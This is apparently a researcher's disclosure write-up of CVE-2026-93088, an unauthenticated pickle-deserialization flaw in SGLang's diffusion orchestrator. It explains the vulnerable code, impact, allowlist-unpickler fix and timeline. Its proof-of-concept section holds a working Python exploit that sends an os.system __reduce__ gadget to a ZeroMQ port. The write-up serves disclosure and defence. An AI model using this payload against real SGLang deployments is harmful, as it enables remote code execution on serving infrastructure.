---
title: "SGLang: Unauthenticated Code Execution on the Diffusion Orchestrator"
date: 2026-12-16
target: "sgl-project/sglang"
severity: Critical
identifier: "CVE-2026-93088"
advisory_url: "https://github.com/sgl-project/sglang/security/advisories/GHSA-fm7p-7wpc-xq28"
summary: "SGLang's diffusion disaggregation orchestrator binds a ZeroMQ ROUTER socket with no authentication and decoded the last frame of every request with pickle.loads. Any client that could reach the port ran arbitrary code on the orchestrator. The same bug class already had three coordinated CVEs in this codebase, fixed by a shared restricted unpickler, but this sink was never covered, and a community PR that would have fixed it was closed by a stale-PR bot. Fixed in 1.0.0 by an allowlist-based unpickler."
---

## Summary

SGLang's diffusion disaggregated serving runs a `DiffusionServer` orchestrator
that receives requests on a ZeroMQ ROUTER socket. The socket has no
authentication, and from 0.5.11 through 0.5.23 the orchestrator decoded the last
frame of every request with `pickle.loads`. Any client that could reach the port
executed arbitrary code on the orchestrator process. Disaggregated deployments
are commonly started with `--host 0.0.0.0`, which is exactly what exposes the
port to the network.

This is CVE-2026-93088, published on the SGLang repository as
[GHSA-fm7p-7wpc-xq28](https://github.com/sgl-project/sglang/security/advisories/GHSA-fm7p-7wpc-xq28)
(Critical, CVSS 9.8, CWE-502). The advisory credits several reporters, including
me. The fix that shipped in 1.0.0 is PR #49290, which I authored.

## Background

SGLang serves large language and multimodal models. Its multimodal diffusion
path can run in a disaggregated mode, where separate worker processes for
encoding, denoising, and decoding talk to a central orchestrator over ZeroMQ.
The orchestrator is the `DiffusionServer` in
`python/sglang/multimodal_gen/runtime/disaggregation/orchestrator.py`. It binds
a frontend ROUTER socket on `tcp://<host>:<scheduler_port>`, where `<host>`
comes from the `--host` flag. The whole point of the disaggregated mode is that
workers on other hosts reach this socket, so an operator sets `--host` to a real
address, and the common case is `0.0.0.0`.

This bug class was not new to SGLang. The project already had three
CERT/CC-coordinated CVEs for unauthenticated pickle over ZeroMQ in this same
codebase: CVE-2026-3059 in the scheduler broker, CVE-2026-3060 in the encoder
receiver, and CVE-2026-3989 in a replay script. All three were fixed by routing
the decode through a shared `SafeUnpickler` in `srt/utils/common.py`. A grep for
`SafeUnpickler` across the tree showed only a handful of files referencing it,
and the diffusion orchestrator was not one of them. Its decode was still raw.

There was also a near miss on the fix side. A community PR, #30804, set out to
replace raw `pickle.loads` with the safe variant across thirteen distributed
call sites, and it listed `orchestrator.py` among them. That PR was closed
unmerged by an automated stale-PR bot, with a message about having too many idle
open PRs, never reviewed on merit. The vulnerable decode stayed on `main`.

## The vulnerability

The orchestrator's client handler read a multipart ZeroMQ message and passed its
last frame straight to `pickle.loads`:

```python
def _handle_client_request(self, frames):
    identity = frames[0]
    payload = frames[-1]
    reqs = pickle.loads(payload)   # unauthenticated remote input
    ...
```

`pickle.loads` is not a parser. It is an interpreter for a small stack language
that can import modules and call objects during deserialization. A pickle stream
can carry a `__reduce__` directive that names a callable and its arguments, and
the unpickler invokes it. Feeding attacker bytes to `pickle.loads` is therefore
equivalent to handing the attacker a function call in the server process.

The ROUTER socket enforced nothing before that call. There was no shared secret,
no CURVE keys, no peer check, no allowlist of expected message types. A ZeroMQ
DEALER could connect to the port and send a frame, and the orchestrator
deserialized it.

## Proof of concept

The bug was confirmed end to end against the real, unmodified orchestrator. The
server was started so its frontend ROUTER bound to a real TCP address. A separate
process then connected as a plain ZeroMQ DEALER with no credentials and sent one
message whose final frame was a pickle payload built from a `__reduce__` gadget:

```python
import os, pickle, zmq

class Exploit:
    def __reduce__(self):
        return (os.system, ("id > /tmp/sglang_rce_proof",))

ctx = zmq.Context()
sock = ctx.socket(zmq.DEALER)
sock.connect("tcp://TARGET:PORT")
sock.send_multipart([b"", pickle.dumps(Exploit())])
```

The orchestrator received the frame, called `pickle.loads` on it, and ran the
gadget. The command executed as the orchestrator user and wrote its output to
disk. No authentication step stood between the socket and the deserializer.

## Impact

Unauthenticated remote code execution on the orchestrator of a diffusion
disaggregated deployment. The preconditions are a `--disagg-role server`
orchestrator whose scheduler port is reachable, which is the normal shape of
disaggregated serving and the reason the port is bound to a routable address.
The executed code runs with the orchestrator's privileges, so it reaches model
weights, any credentials in the environment, and the rest of the serving
cluster the orchestrator can talk to. The vendor rated this Critical, CVSS 9.8,
`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`, the same vector assigned to the earlier
pickle CVEs in this codebase.

## The fix

PR #49290 removed the raw `pickle.loads` from the orchestrator and replaced it
with an allowlist-based unpickler. Rather than reuse the generic `SafeUnpickler`
alone, the merged change added a dedicated transport module,
`multimodal_gen/runtime/disaggregation/transport/request.py`, with a
`RequestUnpickler` that resolves only a server-side allowlist of request types.
The orchestrator now decodes with that unpickler:

```python
reqs = RequestUnpickler(payload, self._request_pickle_globals).load()
```

A pickle stream can still be received, but it can only construct the handful of
types the server expects. A `__reduce__` gadget naming `os.system` or any other
callable outside the allowlist is rejected before it runs. The change shipped in
SGLang 1.0.0, and a unit test asserts that an unsafe global is blocked.

For older releases the advisory notes the operational control that always
applied: the orchestrator's ports are an internal channel, so restricting the
scheduler port of the `--disagg-role server` process to trusted hosts with a
firewall or network policy keeps untrusted clients off the socket.

## Timeline

- 2026-09-21: Reported privately to the vendor
- 2026-11-17: Fix merged (PR #49290)
- 2026-12-16: Fix released in 1.0.0, advisory GHSA-fm7p-7wpc-xq28 published

## Disclosure

Public advisory:
[GHSA-fm7p-7wpc-xq28](https://github.com/sgl-project/sglang/security/advisories/GHSA-fm7p-7wpc-xq28)
(CVE-2026-93088). Fix: SGLang PR #49290, released in 1.0.0. Related prior pickle
CVEs in the same codebase: CVE-2026-3059, CVE-2026-3060, CVE-2026-3989.
